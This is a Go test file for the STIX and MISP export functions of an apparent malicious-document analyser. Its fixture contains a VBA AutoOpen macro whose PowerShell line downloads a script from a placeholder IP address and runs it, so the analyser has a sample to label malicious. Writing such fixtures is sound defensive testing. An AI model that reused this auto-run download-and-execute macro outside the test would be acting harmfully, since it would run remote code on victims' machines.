package export_test

import (
	"archive/zip"
	"bytes"
	"context"
	"encoding/json"
	"strings"
	"testing"
	"time"

	maldoctrace "github.com/debugactiveprocess/MaldocTrace"
	"github.com/debugactiveprocess/MaldocTrace/export"
	"github.com/debugactiveprocess/MaldocTrace/report"
)

// sample is a ZIP whose member is VBA text that downloads a script.
func sample(t *testing.T) *report.Report {
	t.Helper()
	var buf bytes.Buffer
	zw := zip.NewWriter(&buf)
	w, _ := zw.Create("docs/macro.txt")
	w.Write([]byte("Sub AutoOpen()\r\nDim u As String\r\nu = \"http://192.0.2.10/\" & \"a.ps1\"\r\nShell \"powershell -c iwr \" & u & \" | iex\"\r\nEnd Sub\r\n"))
	zw.Close()
	r := maldoctrace.AnalyzeFromBytes(context.Background(), buf.Bytes(), "loader.zip", maldoctrace.Options{})
	if r.Chain == nil || r.Verdict != "malicious" {
		t.Fatalf("verdict=%s chain=%v", r.Verdict, r.Chain)
	}
	return r
}

func roundTrip(t *testing.T, v any) map[string]any {
	t.Helper()
	b, err := json.Marshal(v)
	if err != nil {
		t.Fatal(err)
	}
	var m map[string]any
	if err := json.Unmarshal(b, &m); err != nil {
		t.Fatal(err)
	}
	return m
}

func TestSTIXBundle(t *testing.T) {
	r := sample(t)
	b := roundTrip(t, export.STIX(r, time.Date(2026, 12, 8, 10, 0, 0, 0, time.UTC)))
	if b["type"] != "bundle" || !strings.HasPrefix(b["id"].(string), "bundle--") {
		t.Fatalf("bundle=%v", b["id"])
	}
	ids := map[string]map[string]any{}
	types := map[string]int{}
	for _, x := range b["objects"].([]any) {
		o := x.(map[string]any)
		if o["spec_version"] != "2.1" {
			t.Fatalf("spec_version missing: %v", o)
		}
		ids[o["id"].(string)] = o
		types[o["type"].(string)]++
	}
	for _, typ := range []string{"malware-analysis", "file", "process", "url", "ipv4-addr", "indicator", "relationship"} {
		if types[typ] == 0 {
			t.Errorf("no %s object: %v", typ, types)
		}
	}
	for id, o := range ids {
		for k, v := range o {
			if strings.HasSuffix(k, "_ref") && ids[v.(string)] == nil {
				t.Errorf("%s.%s dangling: %v", id, k, v)
			}
			if strings.HasSuffix(k, "_refs") {
				for _, x := range v.([]any) {
					if ids[x.(string)] == nil {
						t.Errorf("%s.%s dangling: %v", id, k, x)
					}
				}
			}
		}
		if o["type"] == "malware-analysis" {
			if o["result"] != "malicious" || o["product"] != "maldoctrace" || ids[o["sample_ref"].(string)]["hashes"].(map[string]any)["SHA-256"] != r.File.SHA256 {
				t.Errorf("malware-analysis=%v", o)
			}
		}
		if o["type"] == "indicator" && strings.Contains(o["pattern"].(string), "url:value = 'http://192.0.2.10/a.ps1'") {
			if o["confidence"].(float64) != 85 {
				t.Errorf("behavioural URL indicator confidence=%v", o["confidence"])
			}
		}
		if o["type"] == "process" && !strings.Contains(o["command_line"].(string), "iwr http://192.0.2.10/a.ps1") {
			t.Errorf("process=%v", o)
		}
	}
	// File observables have the deterministic IDs STIX defines, so the
	// same file gets the same ID in every export.
	again := roundTrip(t, export.STIX(r, time.Now()))
	fileIDs := func(m map[string]any) (out []string) {
		for _, x := range m["objects"].([]any) {
			if o := x.(map[string]any); o["type"] == "file" {
				out = append(out, o["id"].(string))
			}
		}
		return out
	}
	if strings.Join(fileIDs(b), ",") != strings.Join(fileIDs(again), ",") {
		t.Fatal("file IDs are not deterministic")
	}
}

func TestMISPEvent(t *testing.T) {
	r := sample(t)
	m := roundTrip(t, export.MISP(r, time.Date(2026, 12, 8, 10, 0, 0, 0, time.UTC)))
	e := m["Event"].(map[string]any)
	if e["threat_level_id"] != "1" || e["date"] != "2026-12-08" || !strings.Contains(e["info"].(string), "malicious - loader.zip") {
		t.Fatalf("event=%v", e)
	}
	objs := map[string]map[string]any{}
	names := map[string]int{}
	for _, x := range e["Object"].([]any) {
		o := x.(map[string]any)
		objs[o["uuid"].(string)] = o
		names[o["name"].(string)]++
	}
	if names["file"] < 2 || names["process"] != 1 {
		t.Fatalf("objects=%v", names)
	}
	refs := 0
	for _, o := range objs {
		for _, x := range asList(o["ObjectReference"]) {
			ref := x.(map[string]any)
			if objs[ref["referenced_uuid"].(string)] == nil {
				t.Errorf("dangling reference %v", ref)
			}
			refs++
		}
	}
	if refs == 0 {
		t.Fatal("no object references")
	}
	var url map[string]any
	for _, x := range e["Attribute"].([]any) {
		a := x.(map[string]any)
		if a["type"] == "url" && a["value"] == "http://192.0.2.10/a.ps1" {
			url = a
		}
	}
	if url == nil || url["to_ids"] != true || url["category"] != "Network activity" {
		t.Fatalf("url attribute=%v", url)
	}
	var tags []string
	for _, x := range e["Tag"].([]any) {
		tags = append(tags, x.(map[string]any)["name"].(string))
	}
	if tags[0] != `maldoctrace:verdict="malicious"` {
		t.Fatalf("tags=%v", tags)
	}
}

func asList(v any) []any {
	l, _ := v.([]any)
	return l
}
